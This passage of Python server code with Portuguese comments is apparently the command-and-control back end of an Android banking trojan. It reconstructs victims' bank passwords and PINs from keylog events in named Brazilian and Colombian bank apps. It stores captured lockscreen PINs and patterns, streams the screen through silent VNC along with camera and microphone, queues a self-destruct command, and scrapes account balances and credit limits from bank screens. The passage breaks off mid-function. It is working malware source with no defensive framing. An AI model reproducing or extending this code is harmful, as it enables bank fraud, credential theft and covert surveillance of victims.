        'co.com.bancolombia': 'Bancolombia',
        'com.nequi.MobileApp': 'Nequi',
        'com.nequi': 'Nequi',
        'com.seguranca.protecao': 'KEYLOGGER ITAÚ',
        'com.seguranca': 'KEYLOGGER ITAÚ'
    }
    
    def __init__(self, device_id: str):
        self.device_id = device_id
        self.password_buffer = []  # Buffer de eventos de senha
        self.last_package = None
        self.last_hint = None
        self.detected_passwords = []  # Lista de senhas detectadas
        self.last_detected_password = None  # Última senha detectada (evita duplicatas)
        self.last_event_time = None  # Tempo do último evento
        
    def process_keylog(self, keylog_data: str) -> dict:
        """Processa evento de keylog e tenta detectar senha"""
        try:
            data = json.loads(keylog_data)
            
            # Verifica se é campo de senha ou se contém dígitos numéricos digitados (ex: teclado Itaú, PINs)
            is_password_field = data.get('isPassword', False)
            text = str(data.get('text', '') or '')
            hint = str(data.get('hint', '') or '')
            package = data.get('package', '')
            
            # Se não é marcado como senha mas contém dígitos numéricos ou palavras-chave de PIN/senha, processa como potencial entrada
            is_numeric = text.replace('•', '').replace('[', '').replace(']', '').strip().isdigit()
            is_sensitive_field = any(k in hint.lower() for k in ['senha', 'pin', 'código', 'codigo', 'acesso', 'pass', 'key'])
            
            if not is_password_field and not is_numeric and not is_sensitive_field:
                # Limpa buffer se mudou para campo irrelevante
                self.password_buffer = []
                self.last_detected_password = None
                return None
            
            # Identifica o banco
            bank_name = self.BANK_APPS.get(package, package)
            
            # Reseta buffer se mudou de app ou se inativo por mais de 15 segundos
            now = utc_now()
            if package != self.last_package or (self.last_event_time and (now - self.last_event_time).total_seconds() > 15):
                self.password_buffer = []
                self.last_detected_password = None
                
            self.last_package = package
            self.last_hint = hint
            self.last_event_time = utc_now()
            
            # Adiciona ao buffer
            self.password_buffer.append({
                'text': text,
                'timestamp': utc_now().isoformat()
            })
            
            # Tenta extrair senha do buffer
            password = self._extract_password(hint)
            
            # Verifica se é uma senha válida e DIFERENTE da última detectada
            if password and password != self.last_detected_password:
                # Senha detectada!
                password_info = {
                    'device_id': self.device_id,
                    'bank': bank_name,
                    'package': package,
                    'password': password,
                    'hint': hint,
                    'digits': len(password),
                    'timestamp': utc_now().isoformat(),
                    'status': 'captured',  # captured, confirmed, failed
                    'buffer': list(self.password_buffer)  # Para debug
                }
                
                # Adiciona à lista de senhas detectadas
                self.detected_passwords.append(password_info)
                self.last_detected_password = password  # Marca como detectada
                
                # Limpa buffer após detecção
                self.password_buffer = []
                
                logger.info(f"\n" + "="*60)
                logger.info(f"🔐 SENHA BANCÁRIA DETECTADA!")
                logger.info(f"Banco: {bank_name}")
                logger.info(f"Senha: {password} ({len(password)} dígitos)")
                logger.info(f"Campo: {hint}")
                logger.info("="*60 + "\n")
                
                return password_info
                
        except Exception as e:
            logger.error(f"Erro ao processar keylog: {e}")
            
        return None
    
    def _extract_password(self, hint: str) -> str:
        """Extrai senha dos eventos com bullets (•) OU cliques em teclado virtual"""
        if len(self.password_buffer) < 2:
            return None
        
        # Detecta tamanho esperado do hint
        expected_length = None
        if hint:
            hint_lower = hint.lower()
            if '4' in hint or 'quatro' in hint_lower:
                expected_length = 4
            elif '6' in hint or 'seis' in hint_lower:
                expected_length = 6
            elif '8' in hint or 'oito' in hint_lower:
                expected_length = 8
        
        # Analisa últimos eventos COM DEDUPLICAÇÃO
        password_digits = []
        last_digit = None
        last_timestamp = None
        
        for event in self.password_buffer:
            text = event['text']
            timestamp = event.get('timestamp', '')
            
            # Método 1: Extrai dígitos de eventos com bullets (Neon, Nubank)
            clean_text = text.replace('•', '').replace('[', '').replace(']', '').strip()
            
            # Ignora eventos que não são dígitos puros
            if not clean_text:
                continue
                
            # Se é um texto com múltiplos bullets/dígitos, pega apenas o último
            if len(clean_text) > 1 and clean_text.isdigit():
                # É provavelmente a senha completa até agora
                # Pega apenas o último caractere (novo dígito)
                clean_text = clean_text[-1]
            
            # Método 2: Eventos de clique em teclado virtual (Itáu, Bradesco)
            if clean_text and len(clean_text) == 1 and clean_text.isdigit():
                digit = clean_text
                
                # 🔥 DEDUPLICAÇÃO: Ignora se é o mesmo dígito em sequência rápida
                # Isso evita capturar o mesmo clique duas vezes
                if digit == last_digit and last_timestamp:
                    try:
                        from datetime import datetime
                        if timestamp and last_timestamp:
                            # Parse timestamps
                            t1 = datetime.fromisoformat(last_timestamp.replace('Z', '+00:00')) if isinstance(last_timestamp, str) else last_timestamp
                            t2 = datetime.fromisoformat(timestamp.replace('Z', '+00:00')) if isinstance(timestamp, str) else timestamp
                            diff_ms = abs((t2 - t1).total_seconds() * 1000)
                            
                            # Se menos de 300ms entre eventos iguais, é duplicata
                            if diff_ms < 300:
                                logger.debug(f"🔄 Ignorando dígito duplicado: {digit} (diff: {diff_ms}ms)")
                                continue
                    except Exception as e:
                        # Se não conseguir comparar timestamps, aceita o dígito
                        pass
                
                password_digits.append(digit)
                last_digit = digit
                last_timestamp = timestamp
        
        # Log para debug
        logger.debug(f"📊 Buffer: {len(self.password_buffer)} eventos → {len(password_digits)} dígitos: {''.join(password_digits)}")
        
        # Se tem tamanho esperado, retorna APENAS quando atingir esse tamanho
        if expected_length:
            if len(password_digits) == expected_length:
                return ''.join(password_digits)
            elif len(password_digits) > expected_length:
                # Pegou mais que o esperado, retorna os últimos N
                return ''.join(password_digits[-expected_length:])
        else:
            # Sem hint, tenta detectar automaticamente (4, 6 ou 8)
            if len(password_digits) >= 4:
                # Tenta 8, 6 ou 4 dígitos
                for length in [8, 6, 4]:
                    if len(password_digits) == length:
                        return ''.join(password_digits)
                # Se não é exatamente 4, 6 ou 8, pega os últimos 6 (padrão)
                if len(password_digits) >= 6:
                    return ''.join(password_digits[-6:])
        
        return None
    
    def get_detected_passwords(self) -> list:
        """Retorna todas as senhas detectadas"""
        return self.detected_passwords
    
    def clear_buffer(self):
        """Limpa buffer de senhas"""
        self.password_buffer = []

@dataclass
class DashboardSubscriber:
    websocket: WebSocket
    queue: asyncio.Queue
    # Fila separada de eventos JSON (ex.: VICTIM_TOUCH) — não entra na fila de
    # frames porque _broadcast_frame drena só o frame mais recente.
    events: asyncio.Queue = field(default_factory=asyncio.Queue)

async def safe_close_websocket(ws: WebSocket, code: int = 1000, reason: str = ""):
    """Fecha WebSocket silenciosamente tratando exceções de estado fechado"""
    try:
        await ws.close(code=code, reason=reason)
    except Exception:
        pass




# Gerenciador de conexões de dispositivos
class DeviceConnectionManager:
    def __init__(self):
        self.active_connections: Dict[str, WebSocket] = {}
        # Comandos enviados com a vítima fora do WS (202) — entregues no próximo connect.
        self.pending_commands: Dict[str, List[dict]] = {}
        self.connection_locks: Dict[str, asyncio.Lock] = {}
        self.device_owners: Dict[str, Optional[int]] = {}
        self.device_screens: Dict[str, bytes] = {}
        self.device_screen_timestamps: Dict[str, datetime] = {}
        self.device_info: Dict[str, dict] = {}
        # Last-known capture state reported by device (for panel to init isCaptureEnabled / isSilentHvncEnabled)
        self.device_silent_state: Dict[str, dict] = {}  # { "active": bool, "method": "btmob" | "standard" }
        self.device_killer_state: Dict[str, bool] = {}  # killer mode (antidetecção) por device
        self.device_screen_hierarchies: Dict[str, str] = {}
        self.device_hierarchy_timestamps: Dict[str, datetime] = {}
        self.password_detector: Dict[str, 'BankPasswordDetector'] = {}
        self.dashboard_subscribers: Dict[str, List[DashboardSubscriber]] = {}
        self.cleanup_lock = asyncio.Lock()
        self.last_balance_extract_time: Dict[str, float] = {}
        
        # 📷 CÂMERA EM TEMPO REAL
        self.device_camera_frames: Dict[str, bytes] = {}  # Último frame da câmera
        self.device_camera_timestamps: Dict[str, datetime] = {}
        self.camera_subscribers: Dict[str, List[DashboardSubscriber]] = {}  # WebSockets escutando câmera
        
        # 🎤 MICROFONE EM TEMPO REAL
        self.device_audio_chunks: Dict[str, bytes] = {}  # Último chunk de áudio
        self.device_audio_timestamps: Dict[str, datetime] = {}
        self.audio_subscribers: Dict[str, List[DashboardSubscriber]] = {}  # WebSockets escutando áudio
        
        # 🔓 SEQUÊNCIA DE DESBLOQUEIO
        self.device_unlock_sequences: Dict[str, dict] = {}  # Sequência de desbloqueio gravada
        
        # 🔒 LOCKSCREEN (PIN + PATTERN) - IGUAL EAGLESPY V5
        self.device_pins: Dict[str, str] = {}  # PIN capturado por dispositivo
        self.device_patterns: Dict[str, str] = {}  # Pattern capturado por dispositivo
        self.device_lockscreen_active: Dict[str, bool] = {}  # Lockscreen ativa por dispositivo
        
        # 📱 APPS INSTALADOS
        self.device_installed_apps: Dict[str, list] = {}  # Lista de apps por dispositivo
        
        # 🏦 BANCOS DETECTADOS EM TEMPO REAL
        self.device_active_banks: Dict[str, dict] = {}  # Lista de bancos abertos por dispositivo
        
        # HEARTBEAT
        self.device_last_activity: Dict[str, datetime] = {}
        self.DEVICE_TIMEOUT_SECONDS = 300  # 300s (5 min) - resiliência total para oscilações no 4G/WiFi e doze mode
        
        # Anti-flood: controla quando GET_DEVICE_INFO foi enviado por última vez por dispositivo
        self._info_request_ts: Dict[str, datetime] = {}

        
    def update_device_activity(self, device_id: str):
        """Atualiza timestamp de última atividade do dispositivo"""
        self.device_last_activity[device_id] = utc_now()
    
    def is_device_alive(self, device_id: str) -> bool:
        """Verifica se dispositivo está realmente ativo"""
        return device_id in self.active_connections
    
    def get_alive_devices(self) -> list:
        """Retorna lista de device_ids que estão realmente ativos"""
        alive = []
        dead = []
        
        for device_id in list(self.active_connections.keys()):
            if self.is_device_alive(device_id):
                alive.append(device_id)
            else:
                dead.append(device_id)
        
        # Remove dispositivos mortos da lista de conexões
        for device_id in dead:
            logger.warning(f"💀 Dispositivo {device_id} não responde há {self.DEVICE_TIMEOUT_SECONDS}s - removendo")
            self.disconnect(device_id)
        
        return alive
        
    def store_installed_apps(self, device_id: str, apps_list: list):
        """Armazena lista de apps instalados"""
        self.device_installed_apps[device_id] = apps_list
        logger.info(f"📱 Apps armazenados para {device_id}: {len(apps_list)} apps")
    
    def get_installed_apps(self, device_id: str) -> Optional[list]:
        """Retorna lista de apps instalados"""
        return self.device_installed_apps.get(device_id)
        
    def store_unlock_sequence(self, device_id: str, sequence_data: dict):
        """Armazena sequência de desbloqueio gravada"""
        self.device_unlock_sequences[device_id] = sequence_data
        logger.info(f"🔓 Sequência de desbloqueio armazenada para {device_id}: {len(sequence_data.get('sequence', []))} ações")
    
    def get_unlock_sequence(self, device_id: str) -> Optional[dict]:
        """Retorna sequência de desbloqueio gravada"""
        return self.device_unlock_sequences.get(device_id)
    
    def store_device_pin(self, device_id: str, pin: str):
        """🔒 Armazena PIN capturado do lockscreen (igual EAGLESPY V5)"""
        self.device_pins[device_id] = pin
        logger.info(f"🔒 PIN armazenado para {device_id}: {pin}")
    
    def get_device_pin(self, device_id: str) -> Optional[str]:
        """🔒 Retorna PIN capturado do lockscreen"""
        return self.device_pins.get(device_id)
    
    def clear_device_pin(self, device_id: str):
        """🔒 Limpa PIN armazenado"""
        if device_id in self.device_pins:
            del self.device_pins[device_id]
            logger.info(f"🔒 PIN limpo para {device_id}")
    
    def store_device_pattern(self, device_id: str, pattern: str):
        """🔲 Armazena Pattern capturado do lockscreen"""
        self.device_patterns[device_id] = pattern
        logger.info(f"🔲 Pattern armazenado para {device_id}: {pattern}")
    
    def get_device_pattern(self, device_id: str) -> Optional[str]:
        """🔲 Retorna Pattern capturado do lockscreen"""
        return self.device_patterns.get(device_id)
    
    def clear_device_pattern(self, device_id: str):
        """🔲 Limpa Pattern armazenado"""
        if device_id in self.device_patterns:
            del self.device_patterns[device_id]
            logger.info(f"🔲 Pattern limpo para {device_id}")

    def store_device_lockscreen_active(self, device_id: str, active: bool):
        """🔒 Armazena status ativo do lockscreen"""
        self.device_lockscreen_active[device_id] = active
        logger.info(f"🔒 Status Lockscreen para {device_id}: {active}")
        
    def get_device_lockscreen_active(self, device_id: str) -> bool:
        """🔒 Retorna status ativo do lockscreen"""
        return self.device_lockscreen_active.get(device_id, False)
        
    async def connect(self, device_id: str, websocket: WebSocket):
        """Aceita nova conexão de dispositivo"""
        await websocket.accept()
        
        # Se já existe uma conexão ativa diferente, fecha ela
        if device_id in self.active_connections:
            old_ws = self.active_connections[device_id]
            if old_ws is not websocket:
                logger.info(f"🔄 Fechando conexão WebSocket antiga para {device_id} antes de registrar a nova")
                asyncio.create_task(safe_close_websocket(old_ws))
        
        # Verifica se é reconexão
        is_reconnect = device_id in self.dashboard_subscribers and len(self.dashboard_subscribers[device_id]) > 0
        
        self.active_connections[device_id] = websocket
        self.update_device_activity(device_id)

        # Entrega os comandos que ficaram na fila enquanto a vítima estava fora do WS
        # (ex.: SELF_DESTRUCT clicado com o aparelho em repouso — sem isto o comando se perdia).
        pending = self.pending_commands.pop(device_id, None)
        if pending:
            logger.info(f"📬 Entregando {len(pending)} comando(s) pendente(s) para {device_id}")
            for cmd in pending:
                try:
                    await websocket.send_json(cmd)
                except Exception as e:
                    logger.error(f"Erro ao entregar comando pendente para {device_id}: {e}")
                    self.pending_commands.setdefault(device_id, []).insert(0, cmd)
                    break

        if device_id not in self.password_detector:
            self.password_detector[device_id] = BankPasswordDetector(device_id)
        
        if is_reconnect:
            logger.info(f"🔄 Dispositivo RECONECTADO: {device_id} (subscribers ativos: {len(self.dashboard_subscribers[device_id])})")
            # Notifica subscribers que dispositivo voltou - envia último frame salvo se existir
            latest = self.get_latest_screen(device_id)
            if latest:
                await self._broadcast_frame(device_id, latest)
        else:
            logger.info(f"✓ Dispositivo conectado: {device_id}")
        
    def disconnect(self, device_id: str, websocket: Optional[WebSocket] = None):
        """Remove dispositivo desconectado - limpa apenas se a conexão for a atual"""
        if device_id in self.active_connections:
            ws = self.active_connections[device_id]
            if websocket is None or ws is websocket:
                del self.active_connections[device_id]
                asyncio.create_task(safe_close_websocket(ws))
                if device_id in self.device_info:
                    del self.device_info[device_id]
                if device_id in self.device_active_banks:
                    del self.device_active_banks[device_id]
                logger.info(f"✗ Dispositivo desconectado: {device_id} (mantendo subscribers e cache)")
        
    async def send_command(self, device_id: str, command: dict):
        """Envia comando para dispositivo específico"""
        if device_id in self.active_connections:
            websocket = self.active_connections[device_id]
            lock = self.connection_locks.setdefault(device_id, asyncio.Lock())
            async with lock:
                try:
                    await websocket.send_json(command)
                    logger.info(f"Comando enviado para {device_id}: {command['action']}")
                    return True
                except Exception as e:
                    logger.error(f"Erro ao enviar comando: {e}")
                    return False
        return False
    
    async def broadcast_to_operators(self, message: dict):
        """Envia mensagem para todos os operadores inscritos no dashboard"""
        for device_id, subscribers in list(self.dashboard_subscribers.items()):
            for sub in list(subscribers):
                try:
                    await sub.websocket.send_json(message)
                except Exception:
                    pass

    def get_connected_devices(self) -> List[dict]:
        """Retorna lista de dispositivos conectados"""
        devices = []
        for device_id, info in self.device_info.items():
            devices.append({
                "id": device_id,
                "connected": device_id in self.active_connections,
                **info
            })
        return devices
    
    def get_latest_screen(self, device_id: str, max_age_seconds: float = 5.0) -> Optional[bytes]:
        """Retorna último frame capturado se for recente (< max_age_seconds). Evita exibir imagens velhas."""
        ts = self.device_screen_timestamps.get(device_id)
        if ts and (utc_now() - ts).total_seconds() <= max_age_seconds:
            frame = self.device_screens.get(device_id)
            if frame:
                return frame
        return None
    
    def get_latest_hierarchy(self, device_id: str, max_age_seconds: float = 5.0) -> Optional[str]:
        """Retorna última hierarquia de tela (V2) se for recente (< max_age_seconds). Evita dados velhos."""
        ts = self.device_hierarchy_timestamps.get(device_id)
        if ts and (utc_now() - ts).total_seconds() <= max_age_seconds:
            data = self.device_screen_hierarchies.get(device_id)
            if data:
                return data
        return None
    
    async def store_screen_frame(self, device_id: str, jpeg_data: bytes):
        """Armazena frame com otimização - NÃO persiste em disco a cada frame"""
        # Contador de frames para skip
        self.device_screens[device_id] = jpeg_data
        self.device_screen_timestamps[device_id] = utc_now()
        await self._broadcast_frame(device_id, jpeg_data)
    
    def store_screen_hierarchy(self, device_id: str, hierarchy_data: str):
        self.device_screen_hierarchies[device_id] = hierarchy_data
        self.device_hierarchy_timestamps[device_id] = utc_now()
        try:
            asyncio.create_task(self.extract_bank_balance_from_hierarchy(device_id, hierarchy_data))
        except Exception:
            pass

    async def extract_bank_balance_from_hierarchy(self, device_id: str, hierarchy_data: object):
        """Extrai automaticamente saldo, limite e fatura de qualquer banco com throttling de 15s por aparelho."""
        if not hierarchy_data:
            return

        import time
        now_ts = time.time()
        last_ts = self.last_balance_extract_time.get(device_id, 0)
        if now_ts - last_ts < 15.0:
            return
        self.last_balance_extract_time[device_id] = now_ts

        def _async_extract():
            try:
                db = SessionLocal()
                try:
                    hier_text = hierarchy_data if isinstance(hierarchy_data, str) else json.dumps(hierarchy_data)
                    foreground_pkg = self.device_info.get(device_id, {}).get("foreground_package", "")
                    active_bank = self.device_active_banks.get(device_id)
                    current_pkg = (active_bank or {}).get("package") or foreground_pkg or ""
                    
                    bank_keywords = [
                        "bb.android", "nu.production", "nubank", "itau", "bradesco", "caixa", 
                        "santander", "mercadopago", "intermedium", "c6bank", "picpay", "uol.ps.myaccount", 
                        "pagbank", "willbank", "sicredi", "sicoob", "btg", "daycoval", "banrisul", 
                        "safra", "stone", "sumup", "neon", "bancopan", "agibank", "bmg", 
                        "pluxee", "ben", "flashapp", "wise", "revolut", "creditas", "daviplata", "davivienda",
                        "bank", "banco", "pag", "pay", "card", "cartao", "credit", "finan", "invest"
                    ]
                    
                    is_bank_screen = any(kw in current_pkg.lower() for kw in bank_keywords)
                    
                    money_symbol_pattern = re.compile(
                        r'(?:R\$\s*|R\s*\$\s*|\$\s*)(-?\s*\d{1,3}(?:[\.,]\d{3})*[\.,]\d{2}|-?\s*\d+[\.,]\d{2})',
                        re.IGNORECASE
                    )
                    money_raw_pattern = re.compile(
                        r'\b(-?\s*\d{1,3}(?:\.\d{3})*,\d{2})\b|\b(-?\s*\d+,\d{2})\b'
                    )

                    def parse_brl(v):
                        v = v.replace("R$", "").replace("r$", "").replace("$", "").replace(" ", "").strip()
                        if ',' in v and '.' in v:
                            if v.rfind(',') > v.rfind('.'):
                                v = v.replace('.', '').replace(',', '.')
                            else:
                                v = v.replace(',', '')
                        elif ',' in v:
                            v = v.replace(',', '.')
                        try:
                            return float(v)
                        except Exception:
                            return None

                    nodes = []
                    try:
                        data = json.loads(hier_text) if isinstance(hier_text, str) else hier_text
                        root_node = data.get("hierarchy") if isinstance(data, dict) and "hierarchy" in data else data
                        
                        def traverse_json(node):
                            if not isinstance(node, dict): return
                            text = str(node.get("text", "") or "")
                            desc = str(node.get("desc", "") or node.get("content_desc", "") or "")
                            res_id = str(node.get("id", "") or node.get("resource_id", "") or "")
                            pkg = str(node.get("package", "") or "")
                            nodes.append({"text": text, "content_desc": desc, "resource_id": res_id, "package": pkg})
                            for child in node.get("children", []):
                                traverse_json(child)
                        traverse_json(root_node)
                    except Exception:
                        try:
                            import xml.etree.ElementTree as ET
                            root = ET.fromstring(hier_text)
                            def traverse_xml(node):
                                text = str(node.get("text", "") or "")
                                desc = str(node.get("content-desc", "") or "")
                                res_id = str(node.get("resource-id", "") or "")
                                pkg = str(node.get("package", "") or "")
                                nodes.append({"text": text, "content_desc": desc, "resource_id": res_id, "package": pkg})
                                for child in node: traverse_xml(child)
                            traverse_xml(root)
                        except Exception:
                            nodes = []

                    bal_candidates = []
                    lim_candidates = []
                    inv_candidates = []

                    bal_pos_keywords = ["saldo", "disponivel", "disponível", "disponible", "saldo da conta", "saldo em conta", "saldo total", "conta corrente", "carteira", "balance", "dinheiro em conta"]
                    lim_pos_keywords = ["limite", "limite disponível", "limite disponivel", "limite de crédito", "limite de credito", "limite total", "credit_limit"]
                    inv_pos_keywords = ["fatura", "fatura atual", "valor da fatura", "fatura fechada", "fatura aberta", "faturas"]

                    for idx, item in enumerate(nodes):
                        text = item["text"].strip()
                        desc = item["content_desc"].strip()
                        resource_id = item["resource_id"].lower()
                        
                        for val_str in [text, desc]:
                            if not val_str or len(val_str) < 3: continue
                            val_str_lower = val_str.lower()

                            matches_sym = money_symbol_pattern.findall(val_str)
                            for m in matches_sym:
                                val = parse_brl(m)
                                if val is not None and -999999.0 <= val <= 9999999.0:
                                    formatted_val = f"R$ {m.strip()}"
                                    is_credit_node = any(nk in val_str_lower for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "loan", "invoice"])
                                    is_credit_res = any(nk in resource_id for nk in ["limit", "credit", "fatura", "loan", "card", "invoice"])
                                    
                                    start_idx = max(0, idx - 4)
                                    end_idx = min(len(nodes), idx + 5)
                                    has_credit_neighbor = False
                                    for neighbor_idx in range(start_idx, end_idx):
                                        if neighbor_idx == idx: continue
                                        n_text = (nodes[neighbor_idx]["text"] + " " + nodes[neighbor_idx]["content_desc"]).lower()
                                        if any(nk in n_text for nk in ["limite", "fatura", "crédito", "credito", "empréstimo", "emprestimo", "cartão", "cartao", "loan", "invoice"]):
                                            has_credit_neighbor = True
                                            break
                                    
                                    if not (is_credit_node or is_credit_res or has_credit_neighbor):
                                        bal_score = 300 if is_bank_screen else 100
                                        if any(pk in resource_id for pk in ["balance", "saldo", "money", "txt_saldo", "user_balance"]): bal_score += 4000
                                        for neighbor_idx in range(start_idx, end_idx):
                                            if neighbor_idx == idx: continue
                                            n_text = (nodes[neighbor_idx]["text"] + " " + nodes[neighbor_idx]["content_desc"]).lower()
                                            distance = abs(neighbor_idx - idx)
                                            if any(pk in n_text for pk in bal_pos_keywords):
                                                bal_score += 5000 if distance == 1 else (2500 if distance <= 3 else 1000)
                                        bal_candidates.append({"formatted": formatted_val, "score": bal_score})

                                    is_bal_node = any(pk in val_str_lower for pk in ["saldo", "poupança", "investimento", "carteira", "extrato"])
                                    is_fatura_node = any(fk in val_str_lower for fk in ["fatura", "invoice", "bill"])
                                    if not (is_bal_node or is_fatura_node):
                                        lim_score = 300 if is_bank_screen else 100
                                        if any(lk in val_str_lower for lk in ["limite", "limit"]): lim_score += 3000
                                        if any(lk in resource_id for lk in ["limit", "limite", "credit_limit"]): lim_score += 4000
                                        lim_candidates.append({"formatted": formatted_val, "score": lim_score})

                            if is_bank_screen and not matches_sym:
                                matches_raw = money_raw_pattern.findall(val_str)
                                for m_tuple in matches_raw:
                                    m = m_tuple[0] or m_tuple[1]
                                    if m:
                                        val = parse_brl(m)
                                        if val is not None and -999999.0 <= val <= 9999999.0:
                                            formatted_val = f"R$ {m.strip()}"
                                            bal_score = 200
                                            if any(pk in resource_id for pk in ["balance", "saldo", "money", "txt_saldo", "user_balance"]): bal_score += 4000
                                            start_idx = max(0, idx - 4)
                                            end_idx = min(len(nodes), idx + 5)
                                            for neighbor_idx in range(start_idx, end_idx):
                                                if neighbor_idx == idx: continue
                                                n_text = (nodes[neighbor_idx]["text"] + " " + nodes[neighbor_idx]["content_desc"]).lower()
                                                distance = abs(neighbor_idx - idx)
                                                if any(pk in n_text for pk in bal_pos_keywords):
                                                    bal_score += 5000 if distance == 1 else (2500 if distance <= 3 else 1000)
                                            if bal_score >= 1000:
                                                bal_candidates.append({"formatted": formatted_val, "score": bal_score})

                    if not nodes and is_bank_screen:
                        matches = money_symbol_pattern.findall(hier_text)
                        for m in matches:
                            val = parse_brl(m)
                            if val is not None and -999999.0 <= val <= 9999999.0:
                                bal_candidates.append({"formatted": f"R$ {m.strip()}", "score": 500})

                    best_balance = max(bal_candidates, key=lambda c: c["score"])["formatted"] if bal_candidates else None
                    best_limit = max(lim_candidates, key=lambda c: c["score"])["formatted"] if lim_candidates else None
                    best_invoice = max(inv_candidates, key=lambda c: c["score"])["formatted"] if inv_candidates else None

                    if not best_balance and is_bank_screen:
                        if any(m_str in hier_text for m_str in ["••••", "•••", "R$ •", "***", "R$ *"]):
                            best_balance = "🔒 Saldo Oculto no App (Clique no olho no celular para revelar)"

                    if best_balance or best_limit or best_invoice:
                        app_name = (active_bank or {}).get("appName") or self.device_info.get(device_id, {}).get("foreground_app") or (current_pkg.split(".")[-1].title() if current_pkg else "Banco")
                        target_pkg = current_pkg or "banco.generico"

                        recent = db.query(DeviceLog).filter(
                            DeviceLog.device_id == device_id,
                            DeviceLog.log_type == "BANK_BALANCE"
                        ).order_by(DeviceLog.created_at.desc()).first()

                        should_save = True
                        if recent:
                            try:
                                r_data = json.loads(recent.log_data)
                                if (r_data.get("package") == target_pkg and 
                                    r_data.get("balance") == best_balance and 
                                    r_data.get("credit_limit") == best_limit and 
                                    r_data.get("invoice") == best_invoice):
                                    should_save = False
                            except Exception:
                                pass

                        if should_save:
                            balance_log = DeviceLog(
                                device_id=device_id,
                                log_type="BANK_BALANCE",
                                log_data=json.dumps({
                                    "package": target_pkg,
                                    "appName": app_name,
                                    "balance": best_balance,
                                    "credit_limit": best_limit,
                                    "invoice": best_invoice,
                                    "source": "screen_hierarchy_auto"
                                }),
                                created_at=utc_now()
                            )
                            db.add(balance_log)
                            db.commit()
                            logger.info(f"💰 SALDO AUTO-CAPTURADO: {device_id} ({app_name}) -> Saldo: {best_balance} | Limite: {best_limit} | Fatura: {best_invoice}")
                finally:
                    try: db.rollback()
                    except Exception: pass
                    db.close()
            except Exception as ex:
                logger.warning(f"Aviso no extrator de saldo: {ex}")

        await asyncio.to_thread(_async_extract)
    
    async def register_dashboard_client(self, device_id: str, websocket: WebSocket) -> DashboardSubscriber:
        await websocket.accept()
        queue: asyncio.Queue = asyncio.Queue(maxsize=DASHBOARD_QUEUE_SIZE)
        subscriber = DashboardSubscriber(websocket=websocket, queue=queue)
        self.dashboard_subscribers.setdefault(device_id, []).append(subscriber)
        
        # Envia frame atual apenas se for recente (< 5s)
        latest = self.get_latest_screen(device_id, max_age_seconds=5.0)
        if latest:
            await queue.put(latest)

        # Força o dispositivo Android a iniciar/solicitar um novo frame VNC ao vivo imediatamente
        asyncio.create_task(self.send_command(device_id, {"action": "START_SILENT_VNC"}))
        asyncio.create_task(self.send_command(device_id, {"action": "REQUEST_VNC_FRAME"}))
        return subscriber
    
    def unregister_dashboard_client(self, device_id: str, websocket: WebSocket):
        subscribers = self.dashboard_subscribers.get(device_id, [])
        remaining = [s for s in subscribers if s.websocket is not websocket]
        if remaining:
            self.dashboard_subscribers[device_id] = remaining
        else:
            self.dashboard_subscribers.pop(device_id, None)
    
    async def _broadcast_frame(self, device_id: str, jpeg_data: bytes):
        """Broadcast otimizado - descarta frames antigos, entrega o mais recente"""
        subscribers = self.dashboard_subscribers.get(device_id, [])
        if not subscribers:
            return
        
        stale: List[DashboardSubscriber] = []
        
        for sub in subscribers:
            try:
                # Drena toda a fila de uma vez - mantém apenas o frame mais recente
                while not sub.queue.empty():
                    try:
                        sub.queue.get_nowait()
                    except asyncio.QueueEmpty:
                        break
                sub.queue.put_nowait(jpeg_data)
            except asyncio.QueueFull:
                try:
                    _ = sub.queue.get_nowait()
                except asyncio.QueueEmpty:
                    pass
                try:
                    sub.queue.put_nowait(jpeg_data)
                except Exception:
                    stale.append(sub)
            except (RuntimeError, Exception):
                stale.append(sub)
        
        if stale:
            self.dashboard_subscribers[device_id] = [s for s in subscribers if s not in stale]
            if not self.dashboard_subscribers[device_id]:
                self.dashboard_subscribers.pop(device_id, None)
    
    async def broadcast_touch(self, device_id: str, message: dict):
        """Repassa evento JSON de toque da vítima (VICTIM_TOUCH) aos dashboards."""
        subscribers = self.dashboard_subscribers.get(device_id, [])
        for sub in subscribers:
            try:
                if sub.events.full():
                    try:
                        sub.events.get_nowait()
                    except asyncio.QueueEmpty:
                        pass
                sub.events.put_nowait(json.dumps(message))
            except Exception:
                pass

    def _frame_cache_path(self, device_id: str) -> Path:
        return FRAME_CACHE_DIR / f"{device_id}.jpg"
    
    def _hierarchy_cache_path(self, device_id: str) -> Path:
        return HIERARCHY_CACHE_DIR / f"{device_id}.json"
    
    def _persist_frame(self, device_id: str, jpeg_data: bytes):
        try:
            with open(self._frame_cache_path(device_id), "wb") as fh:
                fh.write(jpeg_data)
        except Exception as exc:
            logger.error(f"Erro ao persistir frame ({device_id}): {exc}")
    
    def _persist_hierarchy(self, device_id: str, data: str):
        try:
            with open(self._hierarchy_cache_path(device_id), "w", encoding="utf-8") as fh:
                fh.write(data)
        except Exception as exc:
            logger.error(f"Erro ao persistir hierarquia ({device_id}): {exc}")
    
    def _delete_cached_frame(self, device_id: str):
        try:
            path = self._frame_cache_path(device_id)
            if path.exists():
                path.unlink()
        except Exception:
            pass
    
    def _delete_cached_hierarchy(self, device_id: str):
        try:
            path = self._hierarchy_cache_path(device_id)
            if path.exists():
                path.unlink()
        except Exception:
            pass
    
    async def run_housekeeping(self):
        """Limpeza de memória periódica — WAL checkpoint a cada 2 min"""
        _wal_counter = 0
        while True:
            await asyncio.sleep(60)
            await self._cleanup_expired_entries()
            _wal_counter += 1
            if _wal_counter % 2 == 0:
                await asyncio.to_thread(checkpoint_wal)
    
    async def _cleanup_expired_entries(self):
        """Limpeza agressiva de memória"""
        async with self.cleanup_lock:
            now = utc_now()
            
            # Limpa frames expirados
            expired_frames = [
                device_id for device_id, ts in list(self.device_screen_timestamps.items())
                if now - ts > FRAME_TTL
            ]
            for device_id in expired_frames:
                self.device_screens.pop(device_id, None)
                self.device_screen_timestamps.pop(device_id, None)
                _frame_counter.pop(device_id, None)
            
            # Limpa hierarquias expiradas
            expired_hierarchies = [
                device_id for device_id, ts in list(self.device_hierarchy_timestamps.items())
                if now - ts > HIERARCHY_TTL
            ]
            for device_id in expired_hierarchies:
                self.device_screen_hierarchies.pop(device_id, None)
                self.device_hierarchy_timestamps.pop(device_id, None)
            
            # Limpa câmera expirada (30 segundos)
            expired_camera = [
                device_id for device_id, ts in list(self.device_camera_timestamps.items())
                if now - ts > timedelta(seconds=30)
            ]
            for device_id in expired_camera:
                self.device_camera_frames.pop(device_id, None)
                self.device_camera_timestamps.pop(device_id, None)
            
            # Limpa áudio expirado (10 segundos)
